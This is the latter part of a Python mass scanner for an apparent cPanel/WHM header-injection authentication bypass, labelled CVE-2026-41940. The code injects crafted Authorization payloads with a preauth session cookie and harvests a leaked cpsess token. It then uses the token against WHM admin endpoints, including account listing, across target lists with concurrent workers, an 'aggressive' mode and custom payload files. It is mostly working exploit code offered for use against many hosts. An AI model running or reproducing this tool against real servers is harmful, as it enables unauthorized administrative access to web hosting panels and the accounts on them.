                response_body=response_body,
                response_headers=response_headers,
                payload_type="AUTH_BYPASS_CHAIN",
                evidence=",".join(evidence_parts),
                analysis_status=analysis_status,
                analysis_color=analysis_color,
                flow="auth-bypass",
                phase="preauth",
                canonical_host=canonical_host
            )

        evidence_parts.append("preauth_cookie")
        session_base = session_base_from_cookie(session_cookie)
        session_cookie_encoded = quote(session_base)

        inject_url = f"{target.protocol}://{target.host}:{target.port}/"
        token = None
        for name, payload in config.auth_payloads:
            inject_headers = {
                **base_headers,
                "Authorization": format_auth_header(payload),
                "Cookie": f"whostmgrsession={session_cookie_encoded}"
            }
            inject_response = await request_with_retries(
                client,
                "GET",
                inject_url,
                config.retries,
                config.retry_backoff,
                headers=inject_headers,
                follow_redirects=False
            )
            status_code = inject_response.status_code
            response_headers = normalize_headers(dict(inject_response.headers))
            response_body = inject_response.text[:2000] if inject_response.text else ""
            if status_code in {403, 406, 429} or is_waf_response(response_body, response_headers):
                analysis_status = "WAF_BLOCKED"
                analysis_color = COLOR_WAF
                evidence_parts.append("inject_waf")
                return InjectionResult(
                    target=target,
                    status_code=status_code,
                    response_body=response_body,
                    response_headers=response_headers,
                    payload_type="AUTH_BYPASS_CHAIN",
                    evidence=",".join(evidence_parts),
                    analysis_status=analysis_status,
                    analysis_color=analysis_color,
                    flow="auth-bypass",
                    phase="inject",
                    canonical_host=canonical_host
                )
            token = extract_cpsess_token(response_headers.get("location", ""))
            if not token:
                token = extract_cpsess_token(response_body)
            if token:
                evidence_parts.append("token_leaked")
                evidence_parts.append(f"payload={name.lower()}")
                break

        if not token:
            analysis_status = "TOKEN_NOT_FOUND"
            analysis_color = COLOR_UNKNOWN
            evidence_parts.append("no_token")
            location = response_headers.get("location", "")
            if location and any(keyword in location.lower() for keyword in AUTH_KEYWORDS):
                evidence_parts.append("inject_redirect")
            return InjectionResult(
                target=target,
                status_code=status_code,
                response_body=response_body,
                response_headers=response_headers,
                payload_type="AUTH_BYPASS_CHAIN",
                evidence=",".join(evidence_parts),
                analysis_status=analysis_status,
                analysis_color=analysis_color,
                flow="auth-bypass",
                phase="inject",
                canonical_host=canonical_host
            )

        propagation_paths = (
            AUTH_BYPASS_PROPAGATION_PATHS
            if config.aggressive
            else (AUTH_BYPASS_PROPAGATION_PATHS[:1] if AUTH_BYPASS_PROPAGATION_PATHS else [])
        )
        for path in propagation_paths:
            propagation_url = f"{target.protocol}://{target.host}:{target.port}{path}"
            try:
                propagation_response = await request_with_retries(
                    client,
                    "GET",
                    propagation_url,
                    config.retries,
                    config.retry_backoff,
                    headers={
                        **base_headers,
                        "Cookie": f"whostmgrsession={session_cookie_encoded}"
                    },
                    follow_redirects=False
                )
            except httpx.RequestError:
                continue
            propagation_body = propagation_response.text or ""
            propagation_body_lower = propagation_body.lower()
            is_whm_login = WHM_LOGIN_TITLE_PATTERN.search(propagation_body_lower) or (
                "whm login" in propagation_body_lower and "/login" in propagation_body_lower
            )
            token_denied = "token denied" in propagation_body_lower
            if propagation_response.status_code == 401 and (token_denied or is_whm_login):
                evidence_parts.append(
                    "propagation_token_denied" if token_denied else "propagation_whm_login"
                )

        verify_url = f"{target.protocol}://{target.host}:{target.port}{token}{AUTH_BYPASS_VERIFY_ENDPOINT}"
        verify_response = await request_with_retries(
            client,
            "GET",
            verify_url,
            config.retries,
            config.retry_backoff,
            params=AUTH_BYPASS_VERIFY_PARAMS,
            headers={
                **base_headers,
                "Cookie": f"whostmgrsession={session_cookie_encoded}"
            },
            follow_redirects=False
        )
        status_code = verify_response.status_code
        response_headers = normalize_headers(dict(verify_response.headers))
        response_body = verify_response.text[:2000] if verify_response.text else ""

        if is_version_response_success(response_body, status_code, config.verify_mode):
            analysis_status = "VULNERABLE"
            analysis_color = COLOR_VULNERABLE
            evidence_parts.append("verify_version_ok")
        else:
            listaccts_url = f"{target.protocol}://{target.host}:{target.port}{token}{AUTH_BYPASS_LISTACCTS_ENDPOINT}"
            listaccts_response = await request_with_retries(
                client,
                "GET",
                listaccts_url,
                config.retries,
                config.retry_backoff,
                params=AUTH_BYPASS_LISTACCTS_PARAMS,
                headers={
                    **base_headers,
                    "Cookie": f"whostmgrsession={session_cookie_encoded}"
                },
                follow_redirects=False
            )
            status_code = listaccts_response.status_code
            response_headers = normalize_headers(dict(listaccts_response.headers))
            response_body = listaccts_response.text[:2000] if listaccts_response.text else ""
            if is_listaccts_response_success(response_body, status_code, config.verify_mode):
                analysis_status = "VULNERABLE"
                analysis_color = COLOR_VULNERABLE
                evidence_parts.append("verify_listaccts_ok")

        if analysis_status != "VULNERABLE" and config.aggressive and status_code == 401:
            loadavg_url = f"{target.protocol}://{target.host}:{target.port}{token}/json-api/loadavg"
            loadavg_response = await request_with_retries(
                client,
                "GET",
                loadavg_url,
                config.retries,
                config.retry_backoff,
                params=AUTH_BYPASS_VERIFY_PARAMS,
                headers={
                    **base_headers,
                    "Cookie": f"whostmgrsession={session_cookie_encoded}"
                },
                follow_redirects=False
            )
            status_code = loadavg_response.status_code
            response_headers = normalize_headers(dict(loadavg_response.headers))
            response_body = loadavg_response.text[:2000] if loadavg_response.text else ""
            if status_code == 200:
                analysis_status = "VULNERABLE"
                analysis_color = COLOR_VULNERABLE
                evidence_parts.append("loadavg_ok")

        if analysis_status != "VULNERABLE":
            analysis_status = "TOKEN_LEAKED"
            analysis_color = COLOR_AUTH

    except httpx.RequestError as exc:
        status_code = 0
        response_body = map_httpx_exception(exc)
    except Exception as exc:
        status_code = 0
        response_body = f"ERROR: {type(exc).__name__}: {str(exc)[:100]}"

    return InjectionResult(
        target=target,
        status_code=status_code,
        response_body=response_body,
        response_headers=response_headers,
        payload_type="AUTH_BYPASS_CHAIN",
        evidence=",".join(evidence_parts),
        analysis_status=analysis_status,
        analysis_color=analysis_color,
        flow="auth-bypass",
        phase="verify",
        canonical_host=canonical_host
    )


# ==================== PHASE 3: LOGIC ORACLE ANALYSIS ====================
def classify_response(
    status_code: int,
    response_body: str,
    response_headers: Optional[Dict[str, str]] = None
) -> Tuple[str, str]:
    """Classify response into a status and color"""
    body_lower = response_body.lower() if response_body else ""
    headers = normalize_headers(response_headers or {})
    location = headers.get("location", "")
    location_lower = location.lower()

    if 200 <= status_code < 300:
        if response_has_vuln_markers(response_body):
            return "VULNERABLE", COLOR_VULNERABLE
        if body_indicates_auth_required(body_lower):
            return "AUTH_REQUIRED", COLOR_AUTH
        if is_waf_response(response_body, headers):
            return "WAF_BLOCKED", COLOR_WAF
        return "NON_VULNERABLE_2XX", COLOR_UNKNOWN
    if status_code == 401:
        www_authenticate = headers.get("www-authenticate", "")
        if body_indicates_auth_required(body_lower) or bool(www_authenticate.strip()):
            return "AUTH_REQUIRED", COLOR_AUTH
        return "PATCHED", COLOR_PATCHED
    if status_code in {403, 406, 429}:
        return "WAF_BLOCKED", COLOR_WAF
    if status_code == 404:
        return "ENDPOINT_NOT_FOUND", COLOR_UNKNOWN
    if status_code == 405:
        return "METHOD_NOT_ALLOWED", COLOR_UNKNOWN
    if status_code in {301, 302, 303, 307, 308}:
        if any(keyword in location_lower for keyword in AUTH_KEYWORDS):
            return "AUTH_REDIRECT", COLOR_AUTH
        return "REDIRECT", COLOR_REDIRECT
    if 500 <= status_code < 600:
        return "SERVER_ERROR", COLOR_UNKNOWN
    if status_code == 0:
        if "dns_error" in body_lower:
            return "DNS_ERROR", COLOR_UNKNOWN
        if "tls_error" in body_lower:
            return "TLS_ERROR", COLOR_UNKNOWN
        if "connection_refused" in body_lower:
            return "CONNECTION_REFUSED", COLOR_UNKNOWN
        if "connection_reset" in body_lower:
            return "CONNECTION_RESET", COLOR_UNKNOWN
        if "timeout" in body_lower:
            return "TIMEOUT", COLOR_UNKNOWN
        if "protocol_error" in body_lower:
            return "PROTOCOL_ERROR", COLOR_UNKNOWN
        if "network_error" in body_lower:
            return "NETWORK_ERROR", COLOR_UNKNOWN
        if "error" in body_lower:
            return "UNREACHABLE", COLOR_UNKNOWN
        return "UNKNOWN_ERROR", COLOR_UNKNOWN

    return f"UNKNOWN_{status_code}", COLOR_UNKNOWN


def analyze_responses(responses: List[InjectionResult]) -> List[VulnResult]:
    """
    Phase 3: Logic Oracle Analysis
    Analyze responses against vulnerability patterns
    """
    print_phase_header(3, "Logic Oracle Analysis")

    results: List[VulnResult] = []
    status_counts: Counter = Counter()
    status_colors: Dict[str, str] = {}

    for response in responses:
        if response.analysis_status:
            status = response.analysis_status
            color = response.analysis_color or COLOR_UNKNOWN
        else:
            status, color = classify_response(
                response.status_code,
                response.response_body,
                response.response_headers
            )
        evidence = response.evidence
        if not evidence and status == "VULNERABLE":
            evidence = DEFAULT_EVIDENCE_MARKER
        status_counts[status] += 1
        status_colors.setdefault(status, color)

        result = VulnResult(
            target=response.target.url,
            status=status,
            status_code=response.status_code,
            response_preview=sanitize_response_body(response.response_body),
            timestamp=datetime.now().isoformat(),
            payload_type=response.payload_type,
            evidence=evidence,
            flow=response.flow,
            phase=response.phase,
            canonical_host=response.canonical_host or ""
        )
        results.append(result)

        print_result(response.target.url, status, response.status_code, color, response.payload_type, evidence)

    print(f"\n{COLOR_INFO}Analysis Summary:{Style.RESET_ALL}")
    printed = set()
    for status in SUMMARY_STATUS_ORDER:
        if status in status_counts:
            color = status_colors.get(status, COLOR_UNKNOWN)
            print(f"  {color}{status}: {status_counts[status]}{Style.RESET_ALL}")
            printed.add(status)
    other_count = sum(status_counts.values()) - sum(status_counts[status] for status in printed)
    if other_count:
        print(f"  {COLOR_UNKNOWN}OTHER: {other_count}{Style.RESET_ALL}")

    return results

# ==================== OUTPUT HANDLER ====================
def append_results_to_file(results: List[VulnResult], output_file: str):
    """
    Append vulnerability results to CSV file in real-time
    """
    try:
        header = OUTPUT_HEADER
        file_exists = False
        existing_rows: List[List[str]] = []
        needs_header = True

        try:
            with open(output_file, 'r', newline='') as f:
                reader = csv.reader(f)
                existing_header = next(reader, [])
                file_exists = True
                rewrite_needed = existing_header != header
                if not rewrite_needed:
                    needs_header = False
                else:
                    for row in reader:
                        if len(row) > len(header):
                            normalized_row = row[:len(header)]
                        else:
                            normalized_row = row + [""] * (len(header) - len(row))
                        existing_rows.append(normalized_row)
        except FileNotFoundError:
            file_exists = False
            rewrite_needed = False

        if file_exists and rewrite_needed:
            with open(output_file, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(header)
                writer.writerows(existing_rows)
            needs_header = False

        with open(output_file, 'a', newline='') as f:
            writer = csv.writer(f)
            if not file_exists or needs_header:
                writer.writerow(header)
            for result in results:
                writer.writerow([
                    result.target,
                    result.status,
                    result.status_code,
                    result.payload_type,
                    result.timestamp,
                    result.evidence,
                    result.response_preview,
                    result.flow,
                    result.phase,
                    result.canonical_host
                ])
        
        print(f"\n{COLOR_INFO}Results saved to: {output_file}{Style.RESET_ALL}")
    except IOError as e:
        print(f"{COLOR_ERROR}Error writing to output file: {e}{Style.RESET_ALL}")

# ==================== CLI PARSER ====================
def parse_args(argv: Optional[List[str]] = None) -> argparse.Namespace:
    """Parse command-line arguments"""
    parser = argparse.ArgumentParser(
        description='CVE-2026-41940 Mass Scanner - cPanel Header Injection Vulnerability',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Targets file format (one per line):
  example.com
  example.com:2083
  https://example.com:2083

Examples:
  python scanner.py -l targets.txt -p 2082,2083,2087 -w 50 -o scan_results.csv
  python scanner.py -l targets.txt -p 2083 -t 5 --variant all
  python scanner.py -l targets.txt -p 2083 --flow auth-bypass --verify-mode strict
  python scanner.py -l targets.txt -p 2082 --no-ssl-verify
        """
    )
    
    parser.add_argument('-l', '--list', required=True, 
                       help='Input file with targets (one per line)')
    parser.add_argument('-p', '--ports',
                       help='Comma-separated ports (e.g., 2082,2083,2087). Overrides --port-profile.')
    parser.add_argument('--port-profile', choices=list(PORT_PROFILES.keys()), default=DEFAULT_PORT_PROFILE,
                       help=f'Port profile when --ports is omitted: {", ".join(PORT_PROFILES.keys())} (default: {DEFAULT_PORT_PROFILE})')
    parser.add_argument('-t', '--timeout', type=int, default=DEFAULT_TIMEOUT,
                       help=f'Request timeout in seconds (default: {DEFAULT_TIMEOUT})')
    parser.add_argument('-w', '--workers', type=int, default=DEFAULT_WORKERS,
                       help=f'Number of concurrent workers (default: {DEFAULT_WORKERS})')
    parser.add_argument('-o', '--output', default=DEFAULT_OUTPUT,
                       help=f'Output file path (default: {DEFAULT_OUTPUT})')
    parser.add_argument('--variant', choices=['crlf', 'null', 'all'], default='crlf',
                       help='Legacy payload variant: crlf, null, or all (default: crlf)')
    parser.add_argument('--flow', choices=['legacy', 'auth-bypass', 'all'], default=DEFAULT_FLOW,
                       help='Scan flow: legacy header injection, auth-bypass chain, or all (default: legacy)')
    parser.add_argument('--verify-mode', choices=['standard', 'strict'], default=DEFAULT_VERIFY_MODE,
                       help='Auth-bypass verification mode: standard or strict (default: standard)')
    parser.add_argument('--aggressive', action='store_true',
                       help='Enable extra propagation and fallback verification for auth-bypass flow')
    parser.add_argument('--protocol-preference', choices=list(PROTOCOL_PREFERENCES.keys()), default=DEFAULT_PROTOCOL_PREFERENCE,
                       help='Protocol preference when targets omit scheme (default: https-first)')
    parser.add_argument('--retries', type=int, default=DEFAULT_RETRIES,
                       help=f'Number of retries for network errors (default: {DEFAULT_RETRIES})')
    parser.add_argument('--retry-backoff', type=float, default=DEFAULT_RETRY_BACKOFF,
                       help=f'Base backoff in seconds for retries (default: {DEFAULT_RETRY_BACKOFF})')
    parser.add_argument('--payloads-file',
                       help='Optional file with custom legacy payloads (one per line, optional "name|payload")')
    parser.add_argument('--auth-payloads-file',
                       help='Optional file with custom auth-bypass Basic payloads (one per line, optional "name|base64")')
    parser.add_argument('--no-host-discovery', action='store_true',
                       help='Disable canonical host discovery via /openid_connect/cpanelid')
    parser.add_argument('--no-ssl-verify', action='store_true',
                       help='Disable SSL verification (for self-signed certs)')
    parser.add_argument('--alive-method', choices=['head', 'get', 'head-get'], default=DEFAULT_ALIVE_METHOD,
                       help='Alive check method: head, get, or head-get (default: head-get)')
    parser.add_argument('--raw-payloads', action='store_true',
                       help='Use raw socket requests for payload delivery')
     
    return parser.parse_args(argv)

# ==================== MAIN ASYNC ORCHESTRATOR ====================
async def main():
    """
    Main orchestration function - runs all 3 phases sequentially
    """
    print_banner()
    
    # Parse arguments
    args = parse_args()
    
    try:
        ports = resolve_ports(args.ports, args.port_profile)
    except ValueError as exc:
        print(f"{COLOR_ERROR}Error: {exc}{Style.RESET_ALL}")
        sys.exit(1)
    
    # Validate inputs
    if args.workers < 1:
        print(f"{COLOR_ERROR}Error: Workers must be >= 1{Style.RESET_ALL}")
        sys.exit(1)
    
    if args.timeout < 1:
        print(f"{COLOR_ERROR}Error: Timeout must be >= 1 second{Style.RESET_ALL}")
        sys.exit(1)
    if args.retries < 0:
        print(f"{COLOR_ERROR}Error: Retries must be >= 0{Style.RESET_ALL}")
        sys.exit(1)
    if args.retry_backoff < 0:
        print(f"{COLOR_ERROR}Error: Retry backoff must be >= 0{Style.RESET_ALL}")
        sys.exit(1)

    custom_payloads = load_payloads_file(args.payloads_file, "CUSTOM_")
    auth_custom_payloads = load_payloads_file(args.auth_payloads_file, "AUTH_CUSTOM_")
    auth_payloads = build_auth_payloads(auth_custom_payloads)

    config = ScannerConfig(
        targets_file=args.list,
        ports=ports,
        timeout=args.timeout,
        workers=args.workers,
        output=args.output,
        variant=args.variant,
        verify_ssl=not args.no_ssl_verify,
        alive_method=args.alive_method,
        raw_payloads=args.raw_payloads,
        flow=args.flow,
        verify_mode=args.verify_mode,
        aggressive=args.aggressive,
        retries=args.retries,
        retry_backoff=args.retry_backoff,
        protocol_preference=args.protocol_preference,
        port_profile=args.port_profile,
        discover_host=not args.no_host_discovery,
        custom_payloads=custom_payloads,
        auth_payloads=auth_payloads
    )

    print(f"{COLOR_INFO}Configuration:{Style.RESET_ALL}")
    print(f"  Targets file: {config.targets_file}")
    print(f"  Ports: {config.ports}")
    print(f"  Port profile: {config.port_profile}")
    print(f"  Workers: {config.workers}")
    print(f"  Timeout: {config.timeout}s")
    print(f"  Payload variant: {config.variant.upper()}")
    print(f"  Flow: {config.flow}")
    print(f"  Verify mode: {config.verify_mode}")
    print(f"  Aggressive: {'enabled' if config.aggressive else 'disabled'}")
    print(f"  Protocol preference: {config.protocol_preference}")
    print(f"  Retries: {config.retries}")
    print(f"  Retry backoff: {config.retry_backoff}s")
    print(f"  Host discovery: {'enabled' if config.discover_host else 'disabled'}")
    print(f"  Legacy custom payloads: {len(config.custom_payloads)}")
    print(f"  Auth payload variants: {len(config.auth_payloads)}")
    print(f"  Alive method: {config.alive_method}")
    print(f"  Raw payloads: {'enabled' if config.raw_payloads else 'disabled'}")
    print(f"  Output file: {config.output}")
    print(f"  SSL verification: {'enabled' if config.verify_ssl else 'disabled'}\n")
    
    start_time = time.time()

    target_specs = parse_targets_file(config.targets_file)
    if not target_specs:
        print(f"{COLOR_ERROR}No valid targets found. Exiting.{Style.RESET_ALL}")
        sys.exit(1)

    # ===== PHASE 1: Network Survival =====
    alive_targets = await async_check_alive_targets(target_specs, config)
    
    if not alive_targets:
        print(f"\n{COLOR_ERROR}No alive targets found. Exiting.{Style.RESET_ALL}")
        sys.exit(1)
    
    # ===== PHASE 2: Injection =====
    responses: List[InjectionResult] = []
    if config.flow in {"legacy", "all"}:
        responses.extend(await async_inject_payloads(alive_targets, config))
    if config.flow in {"auth-bypass", "all"}:
        responses.extend(await async_auth_bypass_checks(alive_targets, config))
    
    # ===== PHASE 3: Analysis =====
    results = analyze_responses(responses)
    
    # ===== Output Results =====
    append_results_to_file(results, config.output)
    
    # Print execution time
    elapsed = time.time() - start_time
    print(f"\n{COLOR_INFO}Execution time: {elapsed:.2f}s{Style.RESET_ALL}")

# ==================== ENTRY POINT ====================
if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n\n{COLOR_ERROR}Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(130)
    except Exception as e:
        print(f"\n{COLOR_ERROR}Fatal error: {e}{Style.RESET_ALL}")
        sys.exit(1)
